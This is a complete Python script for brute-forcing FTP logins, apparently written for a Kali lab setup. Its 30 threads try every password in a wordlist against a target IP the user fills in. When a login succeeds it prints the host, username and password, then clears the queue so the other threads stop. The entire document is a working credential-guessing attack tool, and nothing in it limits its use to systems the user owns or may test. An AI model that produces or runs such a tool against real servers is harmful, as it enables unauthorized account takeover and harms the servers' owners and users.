import ftplib
from threading import Thread, Lock
import queue
from colorama import init, Fore

# Initialize
init(autoreset=True)
print_lock = Lock()  # Prevents text from overlapping
found_flag = False   # The "Kill Switch"

# Configuration
host = '192.168.x.x'  # Add your Target Ip
user = 'kali'
port = 21
n_threads = 30
password_file = "passwords.txt"

q = queue.Queue()

def connect_ftp():
    global found_flag
    
    while not q.empty():
        # Stop this thread if another thread already found the password
        if found_flag:
            break
            
        password = q.get()
        server = ftplib.FTP()
        
        try:
            server.connect(host, port, timeout=5)
            server.login(user, password)
            
            # SUCCESS BLOCK
            found_flag = True 
            with print_lock:
                print(f"\n{Fore.GREEN}[+] Found credentials:")
                print(f"{Fore.GREEN}\tHost: {host}")
                print(f"{Fore.GREEN}\tUser: {user}")
                print(f"{Fore.GREEN}\tPass: {password}")
            
            # Clear remaining passwords so threads exit
            with q.mutex:
                q.queue.clear()
            server.quit()
            
        except ftplib.error_perm:
            # We removed the 'Failed' print line from here 
            # so the terminal stays clean.
            pass
        except Exception:
            pass
        finally:
            q.task_done()

def main():
    print(f"{Fore.CYAN}=== FTP Brute-Force Script Started ===")
    
    try:
        with open(password_file, "r") as f:
            for line in f:
                q.put(line.strip())
    except FileNotFoundError:
        print(f"{Fore.RED}[!] Error: {password_file} not found.")
        return

    print(f"[*] Loaded {q.qsize()} passwords. Testing...")

    for _ in range(n_threads):
        t = Thread(target=connect_ftp)
        t.daemon = True
        t.start()

    q.join()
    print(f"\n{Fore.CYAN}=== Script Finished ===")

if __name__ == "__main__":
    main()
if not found_flag:
    print(f"{Fore.YELLOW}[!] No valid password found.")
